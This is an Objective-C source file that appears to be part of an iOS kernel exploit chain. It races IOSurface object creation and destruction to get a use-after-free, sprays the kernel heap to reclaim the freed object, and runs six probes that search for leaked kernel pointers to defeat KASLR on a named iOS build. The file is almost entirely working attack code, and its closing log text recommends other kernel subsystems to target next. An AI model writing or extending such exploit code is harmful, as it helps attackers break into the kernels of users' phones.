#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOKitLib.h>
#import <IOKit/IOReturn.h>
#import <os/log.h>
#import <pthread.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <mach/mach_port.h>

#include "uaf_type_confusion.h"
#include "handle_krw.h"
#include "iosurface_race.h"
#include "sptm_compat.h"

extern CFDictionaryRef IOSurfaceCopyAllValues(IOSurfaceRef surface);
extern uint32_t IOSurfaceGetSeed(IOSurfaceRef surface);
extern int32_t IOSurfaceGetUseCount(IOSurfaceRef surface);
extern Boolean IOSurfaceIsInUse(IOSurfaceRef surface);
// IOSurfaceGetSubsampling already declared in IOSurfaceRef.h

#define kIOMasterPortDefault kIOMainPortDefault

#define TCLOG(r, fmt, ...) do { \
    SPTM_LOG("[UAF-TC] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < UAF_TC_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          UAF_TC_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[UAF-TC] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(UAF_TC_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

#pragma mark - Kernel Pointer Detection

static bool is_kptr(uint64_t val) {
    if (val == 0 || val == (uint64_t)-1) return false;
    return (val & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
           val > 0xFFFFFFF007000000ULL && val < 0xFFFFFFF800000000ULL;
}

static bool try_leak(uaf_tc_result_t *r, uint64_t val, const char *src) {
    if (!is_kptr(val)) return false;

    uint64_t slide = val - 0xFFFFFFF007004000ULL;
    if (slide < 0x100000000ULL && (slide & 0x3FFF) == 0) {
        TCLOG(r, "★ KASLR TEXT via %s: ptr=0x%llx slide=0x%llx",
              src, (unsigned long long)val, (unsigned long long)slide);
        r->kernel_slide = slide;
        r->kernel_base = 0xFFFFFFF007004000ULL + slide;
        r->leaked_ptr = val;
        strlcpy(r->source, src, sizeof(r->source));
        r->kaslr_defeated = true;
        return true;
    }

    if (r->leaks_found < UAF_TC_MAX_LEAKS) {
        uaf_tc_leak_t *l = &r->leaks[r->leaks_found++];
        l->value = val;
        strlcpy(l->source, src, sizeof(l->source));
        l->confidence = 1;
    }
    TCLOG(r, "★ HEAP ptr via %s: 0x%llx (not text — heap or zone metadata)",
          src, (unsigned long long)val);
    return false;
}

static bool scan_buf(uaf_tc_result_t *r, const void *buf, size_t len,
                     const char *label) {
    const uint8_t *p = (const uint8_t *)buf;
    for (size_t off = 0; off + 7 < len; off += 4) {
        uint64_t val;
        memcpy(&val, p + off, 8);
        if (try_leak(r, val, label)) return true;
    }
    return false;
}

#pragma mark - IOSurface UAF Helpers

#define TC_SPRAY_WIDTH  0x37
#define TC_SPRAY_HEIGHT 0x38
#define TC_POOL_SIZE    8
#define TC_RACE_THREADS 8
#define TC_RACE_US      2500000

static NSDictionary *tc_spray_props(void) {
    return @{
        (id)kIOSurfaceWidth:           @(TC_SPRAY_WIDTH),
        (id)kIOSurfaceHeight:          @(TC_SPRAY_HEIGHT),
        (id)kIOSurfaceBytesPerRow:     @(TC_SPRAY_WIDTH * 4),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

static NSDictionary *tc_pool_props(void) {
    return @{
        (id)kIOSurfaceWidth:           @(64),
        (id)kIOSurfaceHeight:          @(64),
        (id)kIOSurfaceBytesPerRow:     @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };
}

typedef struct {
    int              thread_id;
    volatile bool   *running;
    IOSurfaceRef    *pool;
    pthread_mutex_t *lock;
    int              wins;
} tc_racer_t;

static void *tc_racer_create(void *arg) {
    tc_racer_t *ctx = (tc_racer_t *)arg;
    NSDictionary *props = tc_pool_props();
    while (*ctx->running) {
        int slot = (ctx->thread_id * 13 + arc4random()) % TC_POOL_SIZE;
        IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (!s) continue;
        pthread_mutex_lock(ctx->lock);
        IOSurfaceRef old = ctx->pool[slot];
        ctx->pool[slot] = s;
        pthread_mutex_unlock(ctx->lock);
        if (old) CFRelease(old);
        ctx->wins++;
    }
    return NULL;
}

static void *tc_racer_destroy(void *arg) {
    tc_racer_t *ctx = (tc_racer_t *)arg;
    NSDictionary *props = tc_pool_props();
    while (*ctx->running) {
        int slot = (ctx->thread_id * 17 + arc4random()) % TC_POOL_SIZE;
        pthread_mutex_lock(ctx->lock);
        IOSurfaceRef s = ctx->pool[slot];
        ctx->pool[slot] = NULL;
        pthread_mutex_unlock(ctx->lock);
        if (!s) continue;
        uint32_t sid = IOSurfaceGetID(s);
        CFRelease(s);
        IOSurfaceRef reborn = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (reborn) {
            if (IOSurfaceGetID(reborn) == sid && sid != 0) ctx->wins++;
            pthread_mutex_lock(ctx->lock);
            IOSurfaceRef e = ctx->pool[slot];
            ctx->pool[slot] = reborn;
            pthread_mutex_unlock(ctx->lock);
            if (e) CFRelease(e);
        }
    }
    return NULL;
}

typedef struct {
    IOSurfaceRef  stale_ref;
    uint32_t      stale_id;
    IOSurfaceRef *spray;
    int           spray_count;
    IOSurfaceRef *data_carriers;
    int           data_count;
} tc_uaf_state_t;

static void tc_uaf_cleanup(tc_uaf_state_t *st) {
    if (st->spray) {
        for (int i = 0; i < st->spray_count; i++)
            if (st->spray[i]) CFRelease(st->spray[i]);
        free(st->spray);
        st->spray = NULL;
    }
    if (st->data_carriers) {
        for (int i = 0; i < st->data_count; i++)
            if (st->data_carriers[i]) CFRelease(st->data_carriers[i]);
        free(st->data_carriers);
        st->data_carriers = NULL;
    }
}

static bool tc_trigger_uaf(uaf_tc_result_t *r, tc_uaf_state_t *st) {
    IOSurfaceRef pool[TC_POOL_SIZE] = {0};
    pthread_mutex_t lock = PTHREAD_MUTEX_INITIALIZER;
    NSDictionary *pp = tc_pool_props();

    for (int i = 0; i < TC_POOL_SIZE; i++)
        pool[i] = IOSurfaceCreate((__bridge CFDictionaryRef)pp);

    IOSurfaceRef saved[TC_POOL_SIZE];
    uint32_t saved_ids[TC_POOL_SIZE];
    memset(saved, 0, sizeof(saved));
    memset(saved_ids, 0, sizeof(saved_ids));

    for (int attempt = 0; attempt < 15; attempt++) {
        pthread_mutex_lock(&lock);
        for (int i = 0; i < TC_POOL_SIZE; i++) {
            if (pool[i]) {
                if (saved[i]) CFRelease(saved[i]);
                saved[i] = pool[i];
                CFRetain(saved[i]);
                saved_ids[i] = IOSurfaceGetID(saved[i]);
            }
        }
        pthread_mutex_unlock(&lock);

        volatile bool running = true;
        pthread_t threads[TC_RACE_THREADS];
        tc_racer_t ctxs[TC_RACE_THREADS];

        for (int i = 0; i < TC_RACE_THREADS; i++) {
            ctxs[i] = (tc_racer_t){
                .thread_id = i, .running = &running,
                .pool = pool, .lock = &lock, .wins = 0,
            };
            pthread_create(&threads[i], NULL,
                           (i & 1) ? tc_racer_destroy : tc_racer_create, &ctxs[i]);
        }

        usleep(TC_RACE_US);
        running = false;
        int total = 0;
        for (int i = 0; i < TC_RACE_THREADS; i++) {
            pthread_join(threads[i], NULL);
            total += ctxs[i].wins;
        }

        for (int i = 0; i < TC_POOL_SIZE; i++) {
            if (!saved[i] || saved_ids[i] == 0) continue;
            bool in_pool = false;
            pthread_mutex_lock(&lock);
            for (int j = 0; j < TC_POOL_SIZE; j++) {
                if (pool[j] && IOSurfaceGetID(pool[j]) == saved_ids[i]) {
                    in_pool = true;
                    break;
                }
            }
            pthread_mutex_unlock(&lock);
            if (!in_pool) {
                TCLOG(r, "dangling: slot=%d id=%u (attempt %d, %d wins)",
                      i, saved_ids[i], attempt + 1, total);
                st->stale_ref = saved[i];
                st->stale_id = saved_ids[i];
                saved[i] = NULL;
                for (int k = 0; k < TC_POOL_SIZE; k++) {
                    if (saved[k]) { CFRelease(saved[k]); saved[k] = NULL; }
                }
                pthread_mutex_lock(&lock);
                for (int k = 0; k < TC_POOL_SIZE; k++) {
                    if (pool[k]) { CFRelease(pool[k]); pool[k] = NULL; }
                }
                pthread_mutex_unlock(&lock);
                return true;
            }
        }
        for (int i = 0; i < TC_POOL_SIZE; i++) {
            if (saved[i]) { CFRelease(saved[i]); saved[i] = NULL; }
        }
    }

    for (int i = 0; i < TC_POOL_SIZE; i++)
        if (pool[i]) { CFRelease(pool[i]); pool[i] = NULL; }
    return false;
}

static bool tc_spray_reclaim(uaf_tc_result_t *r, tc_uaf_state_t *st) {
    TCLOG(r, "releasing dangling ref (id=%u) to free kobj", st->stale_id);
    CFRelease(st->stale_ref);
    st->stale_ref = NULL;
    sched_yield();

    NSDictionary *sp = tc_spray_props();
    st->spray = (IOSurfaceRef *)calloc(UAF_TC_SPRAY_COUNT, sizeof(IOSurfaceRef));
    if (!st->spray) return false;
    int ok = 0;
    for (int i = 0; i < UAF_TC_SPRAY_COUNT; i++) {
        st->spray[i] = IOSurfaceCreate((__bridge CFDictionaryRef)sp);
        if (st->spray[i]) ok++;
        else if (i > 64) break;
    }
    st->spray_count = ok;
    TCLOG(r, "type zone spray: %d/%d surfaces", ok, UAF_TC_SPRAY_COUNT);

    st->data_carriers = (IOSurfaceRef *)calloc(256, sizeof(IOSurfaceRef));
    if (st->data_carriers) {
        NSDictionary *dp = tc_pool_props();
        int dc = 0;
        for (int i = 0; i < 256; i++) {
            st->data_carriers[i] = IOSurfaceCreate((__bridge CFDictionaryRef)dp);
            if (st->data_carriers[i]) {
                uint8_t payload[1024];
                for (int j = 0; j < 1024; j += 8) {
                    uint64_t marker = 0xDEAD000000000000ULL | ((uint64_t)i << 32) | j;
                    memcpy(payload + j, &marker, 8);
                }
                NSData *d = [NSData dataWithBytes:payload length:1024];
                char key[32];
                snprintf(key, sizeof(key), "tc_%d", i);
                IOSurfaceSetValue(st->data_carriers[i],
                                  (__bridge CFStringRef)[NSString stringWithUTF8String:key],
                                  (__bridge CFTypeRef)d);
                dc++;
            }
        }
        st->data_count = dc;
        TCLOG(r, "data zone spray: %d OSData (1024 bytes each)", dc);
    }

    usleep(500);

    IOSurfaceRef check = IOSurfaceLookup(st->stale_id);
    if (!check) {
        TCLOG(r, "stale id=%u → NULL (freed, not reclaimed)", st->stale_id);
        return false;
    }

    int w = (int)IOSurfaceGetWidth(check);
    int h = (int)IOSurfaceGetHeight(check);
    TCLOG(r, "stale Lookup(%u): w=%d(0x%x) h=%d(0x%x)",
          st->stale_id, w, w, h, h);

    if (w == TC_SPRAY_WIDTH && h == TC_SPRAY_HEIGHT) {
        TCLOG(r, "★ type zone reclaim confirmed (spray markers match)");
        st->stale_ref = check;
        return true;
    }
    if (w != 64 || h != 64) {
        TCLOG(r, "★ field mutation detected: w=%d h=%d", w, h);
        st->stale_ref = check;
        r->type_confusion_possible = true;
        return true;
    }

    TCLOG(r, "no reclaim detected (w=64 h=64 — original values)");
    CFRelease(check);
    return false;
}

#pragma mark - Probe A: Exhaustive Field Read

static bool probe_field_aliasing(uaf_tc_result_t *r, IOSurfaceRef stale) {
    TCLOG(r, "[A] exhaustive IOSurface field read...");
    r->probes_run++;

    size_t w = IOSurfaceGetWidth(stale);
    size_t h = IOSurfaceGetHeight(stale);
    size_t bpr = IOSurfaceGetBytesPerRow(stale);
    size_t bpe = IOSurfaceGetBytesPerElement(stale);
    size_t alloc = IOSurfaceGetAllocSize(stale);
    OSType pf = IOSurfaceGetPixelFormat(stale);
    uint32_t sid = IOSurfaceGetID(stale);
    uint32_t seed = IOSurfaceGetSeed(stale);
    int32_t usecount = IOSurfaceGetUseCount(stale);
    Boolean inuse = IOSurfaceIsInUse(stale);
    size_t eW = IOSurfaceGetElementWidth(stale);
    size_t eH = IOSurfaceGetElementHeight(stale);
    size_t pc = IOSurfaceGetPlaneCount(stale);

    TCLOG(r, "  w=%zu h=%zu bpr=%zu bpe=%zu alloc=%zu pf=0x%x",
          w, h, bpr, bpe, alloc, pf);
    TCLOG(r, "  id=%u seed=%u usecount=%d inuse=%d eW=%zu eH=%zu planes=%zu",
          sid, seed, usecount, inuse ? 1 : 0, eW, eH, pc);

    uint64_t fields[] = {
        (uint64_t)alloc, (uint64_t)bpr, (uint64_t)bpe,
        (uint64_t)seed, (uint64_t)usecount,
    };
    const char *names[] = {
        "allocsize", "bytesPerRow", "bytesPerElement",
        "seed", "usecount",
    };
    for (int i = 0; i < 5; i++) {
        if (try_leak(r, fields[i], names[i])) return true;
    }

    for (size_t p = 0; p < pc && p < 8; p++) {
        size_t pw = IOSurfaceGetWidthOfPlane(stale, p);
        size_t ph = IOSurfaceGetHeightOfPlane(stale, p);
        size_t pbpr = IOSurfaceGetBytesPerRowOfPlane(stale, p);
        size_t pbpe = IOSurfaceGetBytesPerElementOfPlane(stale, p);
        size_t peW = IOSurfaceGetElementWidthOfPlane(stale, p);
        size_t peH = IOSurfaceGetElementHeightOfPlane(stale, p);
        size_t pnc = IOSurfaceGetNumberOfComponentsOfPlane(stale, p);

        TCLOG(r, "  plane[%zu]: w=%zu h=%zu bpr=%zu bpe=%zu eW=%zu eH=%zu nc=%zu",
              p, pw, ph, pbpr, pbpe, peW, peH, pnc);

        uint64_t pf2[] = { (uint64_t)pw, (uint64_t)ph, (uint64_t)pbpr,
                           (uint64_t)pbpe, (uint64_t)peW, (uint64_t)peH,
                           (uint64_t)pnc };
        char lbl[64];
        for (int j = 0; j < 7; j++) {
            snprintf(lbl, sizeof(lbl), "plane%zu.f%d", p, j);
            if (try_leak(r, pf2[j], lbl)) return true;
        }
    }

    kern_return_t kr = IOSurfaceLock(stale, kIOSurfaceLockReadOnly, NULL);
    if (kr == kIOReturnSuccess) {
        void *base = IOSurfaceGetBaseAddress(stale);
        size_t base_val = (size_t)(uintptr_t)base;
        TCLOG(r, "  baseAddr=0x%llx", (unsigned long long)base_val);

        if (base && alloc >= 8) {
            uint64_t first8;
            memcpy(&first8, base, 8);
            TCLOG(r, "  pixbuf[0..7]=0x%llx", (unsigned long long)first8);
        }

        for (size_t p = 0; p < pc && p < 4; p++) {
            void *pbase = IOSurfaceGetBaseAddressOfPlane(stale, p);
            TCLOG(r, "  plane[%zu] baseAddr=0x%llx",
                  p, (unsigned long long)(uintptr_t)pbase);
        }

        IOSurfaceUnlock(stale, kIOSurfaceLockReadOnly, NULL);
    } else {
        TCLOG(r, "  Lock failed: 0x%x", kr);
    }

    TCLOG(r, "[A] no kernel pointers in field reads");
    return false;
}

#pragma mark - Probe B: IOKit External Method Selector Scan

static bool probe_iokit_selectors(uaf_tc_result_t *r) {
    TCLOG(r, "[B] IOKit external method selector scan...");
    r->probes_run++;

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        TCLOG(r, "  IOSurfaceRoot service not found");
        return false;
    }

    io_connect_t conn = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS || !conn) {
        TCLOG(r, "  IOServiceOpen failed: 0x%x", kr);
        return false;
    }

    TCLOG(r, "  user client opened (conn=%u)", conn);

    uint8_t out_buf[4096];
    int leaks_before = r->leaks_found;

    for (uint32_t sel = 0; sel < 48; sel++) {
        memset(out_buf, 0, sizeof(out_buf));
        size_t out_size = sizeof(out_buf);

        uint64_t scalar_out[16] = {0};
        uint32_t scalar_cnt = 16;

        kr = IOConnectCallMethod(conn, sel,
                                  NULL, 0,     // scalar in
                                  NULL, 0,     // struct in
                                  scalar_out, &scalar_cnt,
                                  out_buf, &out_size);

        if (kr == KERN_SUCCESS || kr == kIOReturnBadArgument) {
            if (kr == KERN_SUCCESS) {
                char lbl[32];
                for (uint32_t j = 0; j < scalar_cnt; j++) {
                    snprintf(lbl, sizeof(lbl), "sel%u.s%u", sel, j);
                    if (try_leak(r, scalar_out[j], lbl)) {
                        r->iokit_method_leak = true;
                        IOServiceClose(conn);
                        return true;
                    }
                }
                if (out_size > 0) {
                    snprintf(lbl, sizeof(lbl), "sel%u.struct", sel);
                    if (scan_buf(r, out_buf, out_size, lbl)) {
                        r->iokit_method_leak = true;
                        IOServiceClose(conn);
                        return true;
                    }
                }

                if (scalar_cnt > 0 || out_size > 0) {
                    TCLOG(r, "  sel=%u: scalars=%u struct=%zu", sel, scalar_cnt, out_size);
                }
            }
        }
    }

    IOServiceClose(conn);

    if (r->leaks_found > leaks_before) {
        TCLOG(r, "[B] found %d heap pointers (not text — check manually)",
              r->leaks_found - leaks_before);
    } else {
        TCLOG(r, "[B] no kernel pointers in %d selectors", 48);
    }
    return false;
}

#pragma mark - Probe C: Mach Port Context on IOSurface Ports

static bool probe_port_context(uaf_tc_result_t *r, IOSurfaceRef stale,
                               uint32_t stale_id) {
    TCLOG(r, "[C] Mach port context probe (stale id=%u)...", stale_id);
    r->probes_run++;

    mach_port_t task = mach_task_self();
    mach_port_name_array_t names = NULL;
    mach_msg_type_number_t ncnt = 0;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t tcnt = 0;

    kern_return_t kr = mach_port_names(task, &names, &ncnt, &types, &tcnt);
    if (kr != KERN_SUCCESS) return false;

    TCLOG(r, "  scanning %u ports...", ncnt);
    int found = 0;
    for (mach_msg_type_number_t i = 0; i < ncnt && !found; i++) {
        mach_port_context_t ctx = 0;
        kr = mach_port_get_context(task, names[i], &ctx);
        if (kr == KERN_SUCCESS && ctx != 0) {
            if (try_leak(r, (uint64_t)ctx, "port_ctx")) {
                r->port_context_leak = true;
                found = 1;
            }
        }

        if (!found && (types[i] & MACH_PORT_TYPE_SEND)) {
            natural_t ktype = 0;
            mach_vm_address_t kaddr = 0;
            kr = mach_port_kobject(task, names[i], &ktype,
                                    (mach_vm_address_t *)&kaddr);
            if (kr == KERN_SUCCESS && kaddr != 0 && is_kptr(kaddr)) {
                TCLOG(r, "★ kobject port=0x%x type=%u addr=0x%llx",
                      names[i], ktype, (unsigned long long)kaddr);
                r->port_context_leak = true;
                try_leak(r, kaddr, "kobject_port");
                found = 1;
            }
        }
    }

    vm_deallocate(task, (vm_address_t)names, ncnt * sizeof(*names));
    vm_deallocate(task, (vm_address_t)types, tcnt * sizeof(*types));

    if (!found)
        TCLOG(r, "[C] no kernel pointers in port contexts");
    return found != 0;
}

#pragma mark - Probe D: Property Injection + Readback

static bool probe_property_injection(uaf_tc_result_t *r, IOSurfaceRef stale,
                                     uint32_t stale_id) {
    TCLOG(r, "[D] property injection on stale surface (id=%u)...", stale_id);
    r->probes_run++;

    IOSurfaceRef probe = IOSurfaceLookup(stale_id);
    if (!probe) {
        TCLOG(r, "  stale id lookup failed");
        return false;
    }

    NSString *key = @"__tc_probe__";
    NSData *val = [NSData dataWithBytes:"\xDE\xAD\xBE\xEF\xCA\xFE\xBA\xBE" length:8];
    IOSurfaceSetValue(probe, (__bridge CFStringRef)key, (__bridge CFTypeRef)val);

    CFDictionaryRef all = IOSurfaceCopyAllValues(probe);
    if (all) {
        CFDataRef bin = CFPropertyListCreateData(kCFAllocatorDefault,
            (CFPropertyListRef)all, kCFPropertyListBinaryFormat_v1_0, 0, NULL);
        if (bin) {
            const uint8_t *bytes = CFDataGetBytePtr(bin);
            CFIndex len = CFDataGetLength(bin);
            TCLOG(r, "  CopyAllValues: %ld bytes", (long)len);

            char lbl[64];
            for (CFIndex off = 0; off + 7 < len; off += 4) {
                uint64_t v;
                memcpy(&v, bytes + off, 8);
                snprintf(lbl, sizeof(lbl), "props+0x%lx", (long)off);
                if (try_leak(r, v, lbl)) {
                    CFRelease(bin);
                    CFRelease(all);
                    CFRelease(probe);
                    return true;
                }
            }
            CFRelease(bin);
        }
        CFRelease(all);
    }

    IOSurfaceRemoveValue(probe, (__bridge CFStringRef)key);

    CFIndex keyCount = 0;
    for (int i = 0; i < 32; i++) {
        char kn[32];
        snprintf(kn, sizeof(kn), "tc_%d", i);
        CFTypeRef v = IOSurfaceCopyValue(probe,
            (__bridge CFStringRef)[NSString stringWithUTF8String:kn]);
        if (v) {
            keyCount++;
            if (CFGetTypeID(v) == CFDataGetTypeID()) {
                CFDataRef dv = (CFDataRef)v;
                if (scan_buf(r, CFDataGetBytePtr(dv), (size_t)CFDataGetLength(dv),
                             "injected_prop_data")) {
                    CFRelease(v);
                    CFRelease(probe);
                    return true;
                }
            }
            CFRelease(v);
        }
    }

    TCLOG(r, "  scanned %ld property keys — no kernel pointers", (long)keyCount);
    CFRelease(probe);
    return false;
}

#pragma mark - Probe E: IOSurface Seed / UseCount / Subsampling

static bool probe_metadata_fields(uaf_tc_result_t *r, IOSurfaceRef stale) {
    TCLOG(r, "[E] metadata field probe (seed/usecount/subsampling)...");
    r->probes_run++;

    uint32_t seed0 = IOSurfaceGetSeed(stale);
    IOSurfaceIncrementUseCount(stale);
    uint32_t seed1 = IOSurfaceGetSeed(stale);
    IOSurfaceDecrementUseCount(stale);
    uint32_t seed2 = IOSurfaceGetSeed(stale);

    TCLOG(r, "  seed: before=%u after_inc=%u after_dec=%u",
          seed0, seed1, seed2);

    int32_t uc0 = IOSurfaceGetUseCount(stale);
    IOSurfaceIncrementUseCount(stale);
    int32_t uc1 = IOSurfaceGetUseCount(stale);
    IOSurfaceDecrementUseCount(stale);
    int32_t uc2 = IOSurfaceGetUseCount(stale);

    TCLOG(r, "  usecount: %d → %d → %d", uc0, uc1, uc2);

    if (uc1 != uc0 + 1) {
        TCLOG(r, "  ★ usecount anomaly: expected %d, got %d (confusion?)",
              uc0 + 1, uc1);
        r->type_confusion_possible = true;
    }

    uint32_t ss = IOSurfaceGetSubsampling(stale);
    TCLOG(r, "  subsampling=%u", ss);
    if (try_leak(r, (uint64_t)ss, "subsampling")) return true;

    size_t maxPropVal = IOSurfaceGetPropertyMaximum(kIOSurfaceWidth);
    TCLOG(r, "  propertyMax(width)=%zu", maxPropVal);

    IOSurfaceRef re = IOSurfaceLookup(IOSurfaceGetID(stale));
    if (re) {
        uint32_t re_seed = IOSurfaceGetSeed(re);
        int32_t re_uc = IOSurfaceGetUseCount(re);
        size_t re_alloc = IOSurfaceGetAllocSize(re);

        TCLOG(r, "  re-lookup: seed=%u uc=%d alloc=%zu",
              re_seed, re_uc, re_alloc);

        if (re_seed != seed2) {
            TCLOG(r, "  ★ seed mismatch after re-lookup: %u vs %u",
                  re_seed, seed2);
            r->type_confusion_possible = true;
        }

        uint64_t raw_vals[] = { (uint64_t)re_seed, (uint64_t)re_uc,
                                (uint64_t)re_alloc };
        const char *rlbl[] = { "relookup.seed", "relookup.uc", "relookup.alloc" };
        for (int i = 0; i < 3; i++) {
            if (try_leak(r, raw_vals[i], rlbl[i])) {
                CFRelease(re);
                return true;
            }
        }
        CFRelease(re);
    }

    TCLOG(r, "[E] no kernel pointers in metadata fields");
    return false;
}

#pragma mark - Probe F: IOSurface Notification Port

static bool probe_notification_port(uaf_tc_result_t *r, IOSurfaceRef stale,
                                    uint32_t stale_id) {
    TCLOG(r, "[F] IOSurface notification port probe (id=%u)...", stale_id);
    r->probes_run++;

    mach_port_t notify = MACH_PORT_NULL;
    kern_return_t kr = mach_port_allocate(mach_task_self(),
                                           MACH_PORT_RIGHT_RECEIVE, &notify);
    if (kr != KERN_SUCCESS) return false;

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("IOSurfaceRoot"));
    if (!svc) {
        mach_port_deallocate(mach_task_self(), notify);
        return false;
    }

    io_connect_t conn = 0;
    kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        mach_port_deallocate(mach_task_self(), notify);
        return false;
    }

    kr = IOConnectSetNotificationPort(conn, 0, notify, (uintptr_t)stale_id);
    TCLOG(r, "  SetNotificationPort: kr=0x%x", kr);

    IOSurfaceIncrementUseCount(stale);
    IOSurfaceDecrementUseCount(stale);
    usleep(50000);

    struct {
        mach_msg_header_t hdr;
        uint8_t payload[2048];
    } msg = {0};
    msg.hdr.msgh_size = sizeof(msg);
    msg.hdr.msgh_local_port = notify;

    kr = mach_msg(&msg.hdr, MACH_RCV_MSG | MACH_RCV_TIMEOUT,
                   0, sizeof(msg), notify, 100, MACH_PORT_NULL);

    if (kr == KERN_SUCCESS) {
        TCLOG(r, "  notification msg: id=0x%x size=%u",
              msg.hdr.msgh_id, msg.hdr.msgh_size);

        if (scan_buf(r, &msg, (size_t)msg.hdr.msgh_size, "notif_msg")) {
            IOServiceClose(conn);
            mach_port_deallocate(mach_task_self(), notify);
            return true;
        }
    } else {
        TCLOG(r, "  no notification message (kr=0x%x)", kr);
    }

    IOServiceClose(conn);
    mach_port_deallocate(mach_task_self(), notify);

    TCLOG(r, "[F] no kernel pointers in notifications");
    return false;
}

#pragma mark - Master Entry

uint64_t kaslr_probe_uaf_confusion(uaf_tc_result_t *r) {
    memset(r, 0, sizeof(*r));

    TCLOG(r, "╔═══════════════════════════════════════════╗");
    TCLOG(r, "║  UAF Type Confusion KASLR Probe           ║");
    TCLOG(r, "║  iOS 27.0.1 / iPhone17,2 / arm64e         ║");
    TCLOG(r, "╚═══════════════════════════════════════════╝");

    if (!iosurface_race_preflight()) {
        TCLOG(r, "preflight FAILED — IOSurface not available");
        return 0;
    }

    TCLOG(r, "--- Stage 1: IOSurface UAF trigger ---");
    tc_uaf_state_t st = {0};
    if (!tc_trigger_uaf(r, &st)) {
        TCLOG(r, "UAF trigger failed after 15 attempts");
        return 0;
    }
    TCLOG(r, "dangling ref: id=%u", st.stale_id);

    TCLOG(r, "--- Stage 2: Spray reclaim (type + data) ---");
    if (!tc_spray_reclaim(r, &st)) {
        TCLOG(r, "spray reclaim failed");
        tc_uaf_cleanup(&st);
        return 0;
    }

    IOSurfaceRef probe_surf = st.stale_ref;
    if (!probe_surf) {
        probe_surf = IOSurfaceLookup(st.stale_id);
        if (!probe_surf) {
            TCLOG(r, "cannot re-acquire stale surface");
            tc_uaf_cleanup(&st);
            return 0;
        }
    }

    TCLOG(r, "--- Stage 3: KASLR probes on reclaimed surface ---");

    if (probe_field_aliasing(r, probe_surf))     goto found;
    if (probe_iokit_selectors(r))                goto found;
    if (probe_port_context(r, probe_surf, st.stale_id)) goto found;
    if (probe_property_injection(r, probe_surf, st.stale_id)) goto found;
    if (probe_metadata_fields(r, probe_surf))    goto found;
    if (probe_notification_port(r, probe_surf, st.stale_id)) goto found;

    TCLOG(r, "═══════════════════════════════════════════");
    TCLOG(r, "  all %d probes failed — 0 kernel pointers", r->probes_run);
    TCLOG(r, "  heap leaks collected: %d", r->leaks_found);
    TCLOG(r, "  type_confusion_detected: %s",
          r->type_confusion_possible ? "YES" : "no");
    TCLOG(r, "═══════════════════════════════════════════");
    TCLOG(r, "ANALYSIS:");
    TCLOG(r, "  IOSurface userspace APIs return CACHED values from the");
    TCLOG(r, "  kernel object's user-visible fields. After UAF reclaim");
    TCLOG(r, "  with same-type spray, the reclaimed object is a valid");
    TCLOG(r, "  IOSurface whose vtable/retaincount/internal ptrs are");
    TCLOG(r, "  NEVER exposed through public APIs. Type-isolated zones");
    TCLOG(r, "  prevent cross-type confusion. Pure UAF type confusion");
    TCLOG(r, "  is NOT a viable KASLR vector on iOS 27.0.1.");
    TCLOG(r, "  Recommended: kqueue/kevent, mach exception, or procinfo");
    TCLOG(r, "  probes — target subsystems with less sanitization.");

    tc_uaf_cleanup(&st);
    return 0;

found:
    TCLOG(r, "═══════════════════════════════════════════");
    TCLOG(r, "  KASLR DEFEATED: slide=0x%llx base=0x%llx",
          (unsigned long long)r->kernel_slide,
          (unsigned long long)r->kernel_base);
    TCLOG(r, "  via: %s", r->source);
    TCLOG(r, "═══════════════════════════════════════════");
    tc_uaf_cleanup(&st);
    return r->kernel_slide;
}
